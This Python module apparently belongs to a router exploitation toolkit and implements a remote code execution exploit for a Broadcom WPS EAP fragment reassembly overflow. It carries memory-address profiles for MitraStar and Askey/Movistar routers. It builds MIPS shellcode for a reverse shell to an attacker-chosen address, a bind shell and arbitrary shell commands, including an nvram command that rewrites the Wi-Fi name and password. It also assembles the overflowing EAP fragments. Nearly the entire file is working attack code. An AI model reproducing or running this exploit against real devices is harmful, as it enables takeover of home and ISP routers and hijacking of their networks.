#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Broadcom WPS EAP fragment reassembly overflow (WPSplinter) — payloads & target profiles.

Reference: https://github.com/ricardojoserf/WPSplinter
"""

from __future__ import annotations

import struct
from dataclasses import dataclass, field
from typing import List, Optional

from lib.protocols.wlan.wsc_eap import (
    WPS_FLAG_LF,
    WPS_FLAG_MF,
    WSC_MSG,
    build_eap_wsc_fragment,
)

REASSEMBLY_BUF_OFFSET = 0x0814
RCE_STA_ADDR = 0x00437C00
RCE_OVERFLOW_A0 = 34
RCE_OVERFLOW_FUNC = 38
RCE_OVERFLOW_TICK = 42


@dataclass
class WpsplinterTarget:
    key: str
    name: str
    arch: Optional[str]
    binary_path: Optional[str]
    sta_addr: Optional[int]
    buf_rel_off: int = REASSEMBLY_BUF_OFFSET
    data_header_skip: int = 14
    sc_payload_off: int = 2
    fake_struct_payload_off: int = 0x102
    fake_level2_payload_off: int = 0x202
    level2_ptr_rel_off: int = 0x10
    zero_field_rel_off: int = 4
    type_field_payload_off: int = 0x3CA
    type_field_val: int = 5
    frag1_size: int = 1024
    frag2_size: int = 1450
    overflow_a0_off: int = RCE_OVERFLOW_A0
    overflow_func_off: int = RCE_OVERFLOW_FUNC
    overflow_tick_off: int = RCE_OVERFLOW_TICK
    zero_fill_offsets: List[int] = field(
        default_factory=lambda: [0, 4, 8, 10, 14, 18, 22, 26, 30]
    )
    notes: str = ""

    @property
    def buf_addr(self) -> Optional[int]:
        return None if self.sta_addr is None else self.sta_addr + self.buf_rel_off

    @property
    def data_addr(self) -> Optional[int]:
        b = self.buf_addr
        return None if b is None else b + self.data_header_skip

    @property
    def sc_addr(self) -> Optional[int]:
        d = self.data_addr
        return None if d is None else d + self.sc_payload_off

    @property
    def fake_struct_addr(self) -> Optional[int]:
        d = self.data_addr
        return None if d is None else d + self.fake_struct_payload_off

    @property
    def fake_level2_addr(self) -> Optional[int]:
        d = self.data_addr
        return None if d is None else d + self.fake_level2_payload_off

    @property
    def max_shellcode_len(self) -> int:
        return self.fake_struct_payload_off - self.sc_payload_off

    def missing_for_rce(self) -> List[str]:
        missing = []
        if self.arch is None:
            missing.append("arch")
        if self.sta_addr is None:
            missing.append("sta_addr")
        if self.binary_path is None:
            missing.append("binary_path")
        return missing


MITRASTAR_GPT2541GNAC = WpsplinterTarget(
    key="mitrastar_gpt2541gnac",
    name="MitraStar GPT-2541GNAC",
    arch="mips32be",
    binary_path="wps_monitor",
    sta_addr=RCE_STA_ADDR,
    notes="Verified profile (factory reset).",
)

ASKEY_RTF3505VW = WpsplinterTarget(
    key="askey_rtf3505vw",
    name="Askey RTF3505VW / Movistar GPON HGU",
    arch="mips32be",
    binary_path="/bin/wps_monitor",
    sta_addr=0x004378B0,
    notes="Struct-relative offsets match MitraStar.",
)

WPSPLINTER_TARGETS: dict[str, WpsplinterTarget] = {
    t.key: t for t in (MITRASTAR_GPT2541GNAC, ASKEY_RTF3505VW)
}

SHELLCODE_CREATEFILE = bytes.fromhex(
    "27bdffc03c082f7435086d70afa800003c082f7735087073afa80004"
    "3c08707735086e00afa8000803a020253c05000034a503013c060000"
    "34c601a43c02000034420fa50000000c004080253c08524335084520"
    "afa800103c08575035085370afa800143c086c6935086e74afa80018"
    "3c08657235080a00afa8001c0200202527a500103c06000034c60011"
    "3c02000034420fa40000000c020020253c02000034420fa60000000c"
    "000020253c02000034420fa10000000c"
)


def build_revshell_shellcode(ip_str: str, port: int) -> bytes:
    parts = [int(x) for x in ip_str.split(".")]
    ip_hi = (parts[0] << 8) | parts[1]
    ip_lo = (parts[2] << 8) | parts[3]
    P = lambda x: struct.pack(">I", x)
    sc = b""
    sc += P(0x27BDFFC0)
    sc += P(0x24040002) + P(0x24050002) + P(0x00003025)
    sc += P(0x24021057) + P(0x0000000C)
    sc += P(0x00408025)
    sc += P(0x3C080002) + P(0x35080000 | (port & 0xFFFF)) + P(0xAFA80000)
    sc += P(0x3C080000 | (ip_hi & 0xFFFF)) + P(0x35080000 | (ip_lo & 0xFFFF))
    sc += P(0xAFA80004) + P(0xAFA00008) + P(0xAFA0000C)
    sc += P(0x02002025) + P(0x03A02825) + P(0x24060010)
    sc += P(0x2402104A) + P(0x0000000C)
    sc += P(0x24020FA2) + P(0x0000000C)
    child_code_len = 27
    sc += P(0x14400000 | (child_code_len & 0xFFFF))
    sc += P(0x00000000)
    for fd_num in (0, 1, 2):
        sc += P(0x02002025) + P(0x24050000 | fd_num)
        sc += P(0x24020FDF) + P(0x0000000C)
    sc += P(0x3C082F62) + P(0x3508696E) + P(0xAFA80010)
    sc += P(0x3C082F73) + P(0x35086800) + P(0xAFA80014)
    sc += P(0x27A80010) + P(0xAFA80018) + P(0xAFA0001C)
    sc += P(0x27A40010) + P(0x27A50018) + P(0x00003025)
    sc += P(0x24020FAB) + P(0x0000000C)
    sc += P(0x00002025) + P(0x24020FA1) + P(0x0000000C)
    return sc


def build_bindshell_shellcode(port: int) -> bytes:
    P = lambda x: struct.pack(">I", x)
    sc = b""
    sc += P(0x27BDFFC0)
    sc += P(0x24040002) + P(0x24050002) + P(0x00003025)
    sc += P(0x24021057) + P(0x0000000C)
    sc += P(0x00408025)
    sc += P(0x3C080002) + P(0x35080000 | (port & 0xFFFF)) + P(0xAFA80000)
    sc += P(0xAFA00004) + P(0xAFA00008) + P(0xAFA0000C)
    sc += P(0x02002025) + P(0x03A02825) + P(0x24060010)
    sc += P(0x24021049) + P(0x0000000C)
    sc += P(0x02002025) + P(0x24050001) + P(0x2402104E) + P(0x0000000C)
    sc += P(0x24020FA2) + P(0x0000000C)
    child_code_len = 33
    sc += P(0x14400000 | (child_code_len & 0xFFFF))
    sc += P(0x00000000)
    sc += P(0x02002025) + P(0x00002825) + P(0x00003025)
    sc += P(0x24021048) + P(0x0000000C)
    sc += P(0x00408825)
    for fd_num in (0, 1, 2):
        sc += P(0x02202025) + P(0x24050000 | fd_num)
        sc += P(0x24020FDF) + P(0x0000000C)
    sc += P(0x3C082F62) + P(0x3508696E) + P(0xAFA80010)
    sc += P(0x3C082F73) + P(0x35086800) + P(0xAFA80014)
    sc += P(0x27A80010) + P(0xAFA80018) + P(0xAFA0001C)
    sc += P(0x27A40010) + P(0x27A50018) + P(0x00003025)
    sc += P(0x24020FAB) + P(0x0000000C)
    sc += P(0x00002025) + P(0x24020FA1) + P(0x0000000C)
    return sc


def build_pwn_command(ssid: str, psk: str) -> str:
    lib = "/lib:/lib/private:/usr/lib"
    return (
        f"export LD_LIBRARY_PATH={lib};"
        f"nvram set wl0_ssid={ssid};"
        f"nvram set wl0_wpa_psk={psk};"
        f"nvram commit"
    )


def build_cmd_exec_shellcode(
    target: WpsplinterTarget, cmd: str, aux_payload_off: int = 0x206
) -> tuple[bytes, bytes, int]:
    base = (target.data_addr or 0) + aux_payload_off
    blob = bytearray()

    def put(b: bytes) -> int:
        off = len(blob)
        blob.extend(b)
        return off

    off_binsh = put(b"/bin/sh\x00")
    off_dashc = put(b"-c\x00")
    off_cmd = put(cmd.encode() + b"\x00")
    while len(blob) % 4:
        blob.append(0)
    off_argv = len(blob)
    a_binsh = base + off_binsh
    a_dashc = base + off_dashc
    a_cmd = base + off_cmd
    blob += struct.pack(">IIII", a_binsh, a_dashc, a_cmd, 0)
    a_argv = base + off_argv

    def LI(rt: int, val: int, rs: int | None = None) -> bytes:
        rs = rt if rs is None else rs
        return struct.pack(
            ">II",
            0x3C000000 | (rt << 16) | ((val >> 16) & 0xFFFF),
            0x34000000 | (rs << 21) | (rt << 16) | (val & 0xFFFF),
        )

    sc = b""
    sc += LI(4, a_binsh)
    sc += LI(5, a_argv)
    sc += struct.pack(">I", 0x00003025)
    sc += struct.pack(">I", 0x24020FAB)
    sc += struct.pack(">I", 0x0000000C)
    return sc, bytes(blob), aux_payload_off


def build_rce_frag1_payload(
    target: WpsplinterTarget,
    size: int,
    shellcode: bytes,
    aux_blob: bytes = b"",
    aux_payload_off: int = 0x206,
) -> bytes:
    payload = bytearray(size)
    max_len = target.max_shellcode_len
    sc = shellcode[:max_len] if len(shellcode) > max_len else shellcode
    payload[target.sc_payload_off : target.sc_payload_off + len(sc)] = sc
    if aux_blob:
        ao = aux_payload_off
        payload[ao : ao + len(aux_blob)] = aux_blob
    struct.pack_into(
        ">I",
        payload,
        target.fake_struct_payload_off + target.level2_ptr_rel_off,
        target.fake_level2_addr or 0,
    )
    struct.pack_into(
        ">I",
        payload,
        target.fake_struct_payload_off + target.zero_field_rel_off,
        0,
    )
    struct.pack_into(">I", payload, target.type_field_payload_off, target.type_field_val)
    return bytes(payload)


def build_overflow_fragments(
    target: WpsplinterTarget,
    shellcode: bytes,
    *,
    start_eap_id: int = 2,
    aux_blob: bytes = b"",
    aux_payload_off: int = 0x206,
) -> list[tuple[bytes, str]]:
    fragments: list[tuple[bytes, str]] = []
    eap_id = start_eap_id

    frag1_payload = build_rce_frag1_payload(
        target, target.frag1_size, shellcode, aux_blob, aux_payload_off
    )
    frag1 = build_eap_wsc_fragment(
        identifier=eap_id,
        opcode=WSC_MSG,
        flags=WPS_FLAG_MF | WPS_FLAG_LF,
        payload=frag1_payload,
        declared_length=0xFFFF,
    )
    fragments.append((frag1, "fragment 1 (RCE)"))

    frag2_payload = bytearray(b"\x41" * target.frag2_size)
    struct.pack_into(
        ">I",
        frag2_payload,
        target.frag1_size + target.overflow_a0_off,
        target.fake_struct_addr or 0,
    )
    struct.pack_into(
        ">I",
        frag2_payload,
        target.frag1_size + target.overflow_func_off,
        target.sc_addr or 0,
    )
    struct.pack_into(
        ">I",
        frag2_payload,
        target.frag1_size + target.overflow_tick_off,
        target.sc_addr or 0,
    )
    control = {target.overflow_a0_off, target.overflow_func_off, target.overflow_tick_off}
    for off in target.zero_fill_offsets:
        if target.frag1_size + off + 4 <= target.frag2_size and off not in control:
            overlaps = any(not (off + 4 <= ctrl or off >= ctrl + 4) for ctrl in control)
            if not overlaps:
                struct.pack_into(">I", frag2_payload, target.frag1_size + off, 0)
    frag2 = build_eap_wsc_fragment(
        identifier=eap_id, opcode=WSC_MSG, flags=0, payload=bytes(frag2_payload)
    )
    fragments.append((frag2, "fragment 2 (overflow)"))
    return fragments